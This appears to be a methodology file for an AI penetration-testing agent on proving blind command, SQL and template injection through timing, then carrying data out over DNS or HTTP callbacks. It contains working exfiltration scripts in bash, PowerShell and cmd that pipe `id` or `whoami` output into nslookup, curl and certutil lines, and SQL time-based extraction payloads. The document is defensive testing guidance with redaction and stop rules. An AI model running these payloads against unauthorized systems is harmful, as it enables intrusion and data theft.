---
name: blind-evidence-and-exfil
category: methodology
description: "Methodology for proving a blind injection when an endpoint returns no output: baseline timing, a differential sleep protocol and negative controls across command injection, SQL, template, XXE, SSRF and LDAP or XPath injection, then exfil over a DNS or HTTP out-of-band callback so a silent class becomes evidence."
aliases: ["blind-injection", "blind-rce", "oob-exfiltration"]
depends_on: []
---

# Blind Evidence and Exfiltration

A constant response is not safe: prove the input ran, then carry data out.
`card_scan.php` on a Nortek Linear eMerge E3 access-control appliance (CVE-2019-7256, reopened as CVE-2022-31499) echoed the same JSON while `ReaderNo` reached a shell: `sleep 5` took 5.258s, `sleep 10` took 10.256s, and a DNS callback returned `whoami` as `lighttpd`.
A CVE match is context, never a finding.

## When to Use

- Fixed body, empty 200, or a generic error for every input: no output, no error, no state change.
- A suspected command, SQL, template, XXE, SSRF, LDAP or XPath sink with no in-band oracle, where you must prove which user or host acted.
- Blind SSRF, XXE, command injection, template injection and out-of-band SQL injection are quarantined without a callback recorded on your token.

Skip it when:

- In-band output exists; use `command-injection` or `sql-injection` and save the collaborator.
- The program quarantines blind classes: `record_fact` and hunt a class it pays for.
- `oob_create` says `configured=false`: no public callback exists, so say so and use timing instead of inventing a URL.
- `honeypot_check` scores the service as a likely decoy.

## Inputs

| Input | Source | Decides |
|---|---|---|
| Collaborator | `oob_create`: `token`, `url`, `host_hint`, `expires_at`, `configured` | Whether an out-of-band claim is possible |
| Injection context | How the parameter is parsed (quoted, decoded, int-cast, into a shell) | Which escape reaches it |
| Egress | Can the host resolve DNS, open HTTP, neither, both | Which channel is worth a payload |
| Class | The suspected sink | Timing, boolean, or a network call |

## Step 1: Prove Execution

**Baseline.** Unmodified request three times, median, body hash: the body never changes, so timing is the tell.

**Differential protocol.** One request, one value changed, everything else byte-identical:

1. `sleep 0`, `sleep 5`, `sleep 10` redrawn per run (4s and 9s, not fixed), three samples each, medians.
2. Scaling with the value is execution; a constant extra second on every variant is infrastructure.
3. Repeat after a pause; medians must hold.

**Negative controls.** Two are mandatory:

- The unmodified request in the same window; if it slows too, the network is the cause.
- A parameter that cannot execute (int-cast, enum) or a command that cannot run (misspelled binary): a tarpit stalls these too.

**Conditional probe.** `uname | grep Linux && sleep 5` returned 5.27s: the pipe, `&&` and predicate ran on Linux. Windows: `ver | findstr Windows && ping -n 6 127.0.0.1 >nul`; the false branch must return at baseline.

**Escaping.** Backticks first (sh, bash, appliance), then `$()`, `|`, `&&`, `;`, `%0A`, base64 (`echo <b64> | base64 -d | sh`), `$IFS` for spaces; grammar and bypass live in `command-injection`.

| Char | Encoded | Note |
|---|---|---|
| backtick | `%60` | Command substitution |
| `$` | `%24` | `$()` and `$IFS` |
| `(` `)` | `%28` `%29` | Subshell syntax |
| `&` | `%26` | Splits a form field if raw |
| `\|` | `%7C` | Pipe |
| `;` | `%3B` | Some parsers split on it |
| space | `%20` | `+` is space in a form body; literal `+` is `%2B` |

## Step 2: Choose the Channel

Egress picks the channel; test the cheapest first.

| Channel | Needs | Blocked by | Proves |
|---|---|---|---|
| DNS | Token label; zone reachable from the target's resolver | Internal resolver, NXDOMAIN rewrite, expiry | The resolver asked for a name with your token |
| HTTP | The full `url` on 80/443 | Egress allowlist, TLS interception, proxy auth | The target made the request |
| SMB/UNC | Windows resolving `\\<token>.<host_hint>\share` | 445 blocked | The DNS lookup, not an SMB read |
| ICMP | A host answering pings | Dropped; not recorded | A timing oracle only |
| Timing | A delay primitive | Jitter, caching, tarpits | Execution one bit at a time |

Use `<token>.<host_hint>` where wildcard subdomains resolve, else the `url`.

## Step 3: Carry Data Out

**Labels.** 63 bytes per label, 253 per name. The token is its own 32-hex label, first: the resolver matches the first one, so a data label must never be 32 hex. DNS is case-insensitive: encode hex or lowercase base32, and never read the resolver's casing (DNS 0x20) as data.

**Chunking.** Encode, split into fixed chunks, label each `<data>.<seq>.<token>.<host_hint>` with a zero-padded sequence, for command output or file bytes: one token per chunk with a short `ttl_minutes`, or one per run.

**sh and bash.** Hex keeps labels DNS-safe, 60 characters per 30 bytes:

```bash
d=$(id | od -An -tx1 | tr -d ' \n')
i=0
while [ -n "$d" ]; do
  c=$(printf %s "$d" | cut -c$((i*60+1))-$((i*60+60)))
  nslookup "$c.$i.<token>.<host_hint>" >/dev/null 2>&1
  i=$((i+1))
done
```

`nslookup` sends the query even when it prints "can't find": stdout is silent but the wire is not. The article's `ping -c 1 $(whoami).<collaborator-domain>` returned in 0.5s, the wait moved into DNS, and the logged A query named the user.

**Windows.** cmd breaks on spaces and backslashes:

```bat
for /f "delims=" %u in ('hostname') do nslookup %u.<token>.<host_hint> 2>nul
```

PowerShell for multi-chunk exfil:

```powershell
$d = -join ([Text.Encoding]::UTF8.GetBytes((whoami)) | ForEach-Object { $_.ToString('x2') })
for ($i = 0; $i -lt [math]::Ceiling($d.Length / 60); $i++) {
  $c = $d.Substring($i * 60, [math]::Min(60, $d.Length - $i * 60))
  nslookup "$c.$i.<token>.<host_hint>" 2>$null | Out-Null
}
```

**HTTP fallback.** Data goes in the path after the token, not the query string; headers and body are recorded:

```bash
curl -s -o /dev/null "http://<base-host>/oob/<token>/$i-<hex>"
```

The callback answers `oob:` plus 8 hex of the token, which a reflecting target shows in-band. Windows: `certutil -urlcache -split -f "http://<base-host>/oob/<token>/<hex>" %TEMP%\x`.

**Polling.** `oob_hits(token="<token>", after_id=<highest seen>, wait_seconds=60, limit=50)`: reuse `after_id`, wait up to 120s, newest first; an empty `token` reads every token of the task. DNS hits carry `proto=dns`, data in `host` and `qtype` in `body`; HTTP hits carry `method`, `path`, `user_agent`, `headers`, `body`, `remote_addr`.

## In-Band Alternative

With no collaborator and closed egress, use the timing or boolean channel the class gives you: in-band proof needs no callback.

- Ask every question as a delay. Command injection: `` `[ "$(id -u)" = "0" ] && sleep 5` ``. SQL: `IF(ASCII(SUBSTRING((SELECT user()),1,1))>109,SLEEP(5),0)`, `pg_sleep(5)`, `WAITFOR DELAY '0:0:5'`.
- One character at a time, binary-searching the code point, about seven each.
- Keep the false branch: true 5s and false at baseline is a channel; both delayed is load.
- Re-extract by a second path before believing it.
- This proves execution and yields bytes, not file read or credential exposure; only the bytes prove that.

## Template Trap

An off-the-shelf template for this class confirms it by writing a marker file to a web-readable path and fetching it back over HTTP; that proves the fetch, not the silent sink, and on `card_scan.php` its matcher never fires or fires on a reflection. On a silent endpoint write a probe whose only variable is your value.

## Evidence Bar

- Execution: paste-ready requests, baseline median against payload medians, randomized values, both controls, the conditional probe's false branch.
- Channel: quote the full 32-hex token: the gate matches cited tokens and does not fall back when one never fired. Then the hit: `id`, `proto`, `remote_addr`, `host`, `path` or `headers`, `received_at`.
- DNS: quote `host` as recorded plus `body` with `qtype`; `remote_addr` is the recursive resolver, not the target.
- Impact: execution as a named user (`whoami`, `id`), a hostname, one file line that matters, or a key name without its value. A callback alone is contact; pair it with that impact.

Rejected: a single slow response, no baseline, a delay that does not scale, a hit whose token is not in the finding, a callback from your own egress, probes after expiry, or "blind, not confirmed" after a hit.

## Data Minimization and Redaction

Extract the minimum that proves the claim and stop: `whoami`, `id`, `hostname`, one file line, or a key name. Never a customer record, a password, a table, or `/etc/shadow`; to show a credential store exists, name a key, not a value. Redact secrets and leave anything unexpected out of the finding.

## False Positives and Stop Rules

- Load balancer jitter widens with concurrency; compare medians and keep the delay above the worst spread.
- Caching replays a response and skips the sink: hold the injected value, add a cache buster, confirm the delay tracks.
- A WAF tarpit stalls anything payload-shaped; the misspelled-command control separates it, and if that stalls too you have nothing.
- Resolver caching hides repeats: TTL 0 on the A answer, NXDOMAIN for expired tokens, so use a fresh label and token per attempt.
- One slow response, an unknown resolver, or a 500 is not proof; repeat, check the token is yours, and retry a signal-less payload at most three times.
- Stop and record when both controls reproduce the delay, when `configured=false`, when the payload ran but no hit came back, or when policy forbids out-of-band probes; `record_fact` with what you sent and honest `confidence`.

## Handoff

1. `oob_create` with a `purpose` naming the sink, a short `ttl_minutes` or 0 for the task, `asset_ids` when known; read `configured` first.
2. Send the payloads, then `oob_hits` with `token`, `after_id` and `wait_seconds` until the hit arrives or the budget is spent.
3. `record_fact` for the execution proof and every negative, tied to the intent, `evidence` one line long.
4. `report_finding` with the class, a title naming endpoint and parameter, and evidence quoting the token, hit fields and timing; find exchanges with `traffic_search`, read them with `traffic_get`, set `traffic_refs` roles `baseline` and `proof`.
5. `chain-building` when the sink is one step in a chain, and `honeypot_check` before spending exfil budget.

## Related

- `skills/command-injection/` (shell grammar and filter bypass)
- `skills/ssrf/` (URL sinks that make the best callback targets)
- `skills/sql-injection/` and `skills/ssti/` (query grammar and template sinks)
- `skills/interactsh/` (interactsh-client when the collaborator is unavailable)
- `skills/xxe/`, `skills/ldap-injection/`, `skills/xpath-injection/` (sinks ending in a callback or a boolean)

Oracle selection, calibration and extraction loops beyond the collaborator path are owned by `blind-oracle-harness`.
